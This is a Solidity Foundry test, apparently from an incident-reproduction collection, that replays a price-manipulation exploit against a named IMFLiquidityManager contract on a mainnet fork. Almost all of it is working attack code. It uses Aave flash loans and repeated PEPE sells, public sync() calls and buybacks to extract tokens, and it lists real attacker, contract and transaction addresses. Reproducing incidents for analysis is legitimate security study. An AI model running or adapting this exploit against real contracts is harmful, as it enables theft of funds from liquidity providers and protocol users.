// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~199 USD (393.0M PEPE left the manager for 1,293 USDS at a spot price worth 1,492)
// Attacker : https://etherscan.io/address/0xb10355eac0b27d98824c95a724c9f646dd16b8f9
// Attack Contract : https://etherscan.io/address/0x065ab955f17cef28bb0b50e155cf795deac64fc8
// Vulnerable Contract : https://etherscan.io/address/0xbdfec477b9691fdc4e436431da5f315000fd4f24 (IMFLiquidityManager)
// Attack Tx : https://etherscan.io/tx/0xf069ebae41d6e20649483498adb1592789a9e552b2e959a1e4d3eedae6c047f0
//             https://etherscan.io/tx/0x70d1beb8d299929d41db4428982255155c04ead02d3b3608bd8bdc207ba0697c
//             https://etherscan.io/tx/0x331e5dd9c391e7ffedde5ed711bec0bd21a0a5d333043a9d28b4f9bbf4cef5b1
//
// @Analysis
// sync() is public and re-mints the manager's PEPE as single-sided Uniswap V3 liquidity starting at the
// pool's current tick (or the oracle tick when that is higher). The attacker sells PEPE to push the tick
// down, calls sync() so the PEPE is offered from the low price up, buys it, and repeats. The same
// block carries three such transactions; all three run here.

interface IImfERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IImfV3Pool {
    function swap(address, bool, int256, uint160, bytes calldata) external returns (int256, int256);
}

interface IImfManager {
    function sync() external;
}

interface IImfAave {
    function flashLoanSimple(address, address, uint256, bytes calldata, uint16) external;
}

interface IImfV3Router {
    struct ExactInputParams {
        bytes path;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
    }

    function exactInput(ExactInputParams calldata) external payable returns (uint256);
}

interface IImfV2Router {
    function swapETHForExactTokens(uint256, address[] calldata, address, uint256) external payable returns (uint256[] memory);
}

contract ImfLiquidityManager_exp is BaseTestWithBalanceLog {
    IImfERC20 constant PEPE = IImfERC20(0x6982508145454Ce325dDbE47a25d4ec3d2311933);
    IImfERC20 constant USDS = IImfERC20(0xdC035D45d973E3EC169d2276DDab16f1e407384F);
    IImfERC20 constant USDC = IImfERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IImfERC20 constant WETH = IImfERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
    IImfManager constant MANAGER = IImfManager(0xBDfEC477B9691fDc4e436431Da5f315000FD4f24);
    IImfV3Pool constant PEPE_USDS = IImfV3Pool(0x05B5dba037afa4BBaFacA15bF9F6BFaaad183Fe6);
    IImfV3Pool constant PEPE_WETH = IImfV3Pool(0x11950d141EcB863F01007AdD7D1A342041227b58);
    IImfV3Pool constant USDC_WETH = IImfV3Pool(0x88e6A0c2dDD26FEEb64F039a2c41296FcB3f5640);
    IImfV3Pool constant USDC_USDS = IImfV3Pool(0xa66A2770bC0e0c65B63b5A3BB4560e90F95D6146);
    IImfAave constant AAVE = IImfAave(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2);
    IImfV3Router constant ROUTER = IImfV3Router(0xE592427A0AEce92De3Edee1F18E0157C05861564);

    IImfV2Router constant V2_ROUTER = IImfV2Router(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);

    // One attack transaction: 2 bytes per step. 0 = sync, n > 0 = sell n * 100,000 PEPE, -n = buy with 20 USDS n times.
    struct Round {
        bytes steps;
        int256 pepeToWeth;
        int256 usdcToUsds;
    }

    function setUp() public {
        vm.createSelectFork("mainnet", 26_751_487);
        fundingToken = address(USDC);
        vm.label(address(MANAGER), "IMFLiquidityManager");
    }

    function testExploit() public balanceLog {
        uint256 usdcBefore = USDC.balanceOf(address(this));
        uint256 usdsBefore = USDS.balanceOf(address(this));
        // The attacker's own 140 USDT, swapped to PEPE first (tx 0xde348e68...).
        // Bought with ETH on Uniswap V2, which the attack does not touch.
        vm.deal(address(this), 0.2 ether);
        address[] memory path = new address[](2);
        (path[0], path[1]) = (address(WETH), USDT);
        V2_ROUTER.swapETHForExactTokens{value: 0.2 ether}(140e6, path, address(this), block.timestamp);
        (bool ok,) = USDT.call(abi.encodeWithSignature("approve(address,uint256)", address(ROUTER), 140e6));
        require(ok, "approve");
        ROUTER.exactInput(
            IImfV3Router.ExactInputParams(
                abi.encodePacked(USDT, uint24(500), address(WETH), uint24(3000), address(PEPE)), address(this), block.timestamp, 140e6, 0
            )
        );
        _round(Round(hex"01270000fff300000028000c0000fff500000028000c0000fff700000028000c0000fff9000000280000fffa00000028000c0000fffb0000", 268_450_566_391_099_795_546_116_003, 848_715_840));
        _round(Round(hex"0028000c0000fffb00000028000c0000fffc00000028000c0000fffd00000028000c0000fffd00000028000c0000fffd00000028000c000c0000fffe0000", 88_201_874_629_495_085_186_393_592, 298_722_405));
        _round(Round(hex"0028000c0000fffe00000028000c0000fffe00000028000c000c0000fffe00000028000c000c0000fffe00000028000c000c000c0000ffff000000280000ffff0000", 53_937_541_519_126_139_422_557_493, 83_122_175));
        assertEq(USDC.balanceOf(address(this)) - usdcBefore, 298_549_308);
        assertEq(USDS.balanceOf(address(this)) - usdsBefore, 1_809_879_057_493_269_366);
    }

    receive() external payable {}

    function _round(Round memory r) internal {
        AAVE.flashLoanSimple(address(this), address(USDS), 1900 ether, abi.encode(r), 0);
    }

    function executeOperation(address, uint256, uint256, address, bytes calldata params) external returns (bool) {
        Round memory r = abi.decode(params, (Round));
        for (uint256 i = 0; i < r.steps.length; i += 2) {
            int256 n = int16(uint16(uint8(r.steps[i])) << 8 | uint16(uint8(r.steps[i + 1])));
            if (n == 0) MANAGER.sync();
            else if (n > 0) _swap(PEPE_USDS, PEPE, true, n * 1e23);
            for (; n < 0; n++) _swap(PEPE_USDS, USDS, false, 20 ether);
        }
        int256 weth = -_swap(PEPE_WETH, PEPE, true, r.pepeToWeth);
        _swap(USDC_WETH, WETH, false, weth);
        _swap(USDC_USDS, USDC, true, r.usdcToUsds);
        USDS.approve(address(AAVE), type(uint256).max);
        return true;
    }

    function _swap(IImfV3Pool pool, IImfERC20 tokenIn, bool zeroForOne, int256 amountIn) internal returns (int256 out) {
        uint160 limit = zeroForOne ? 4_295_128_740 : 1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_341;
        (int256 d0, int256 d1) = pool.swap(address(this), zeroForOne, amountIn, limit, abi.encode(tokenIn));
        out = zeroForOne ? d1 : d0;
    }

    function uniswapV3SwapCallback(int256 d0, int256 d1, bytes calldata data) external {
        abi.decode(data, (IImfERC20)).transfer(msg.sender, uint256(d0 > 0 ? d0 : d1));
    }
}
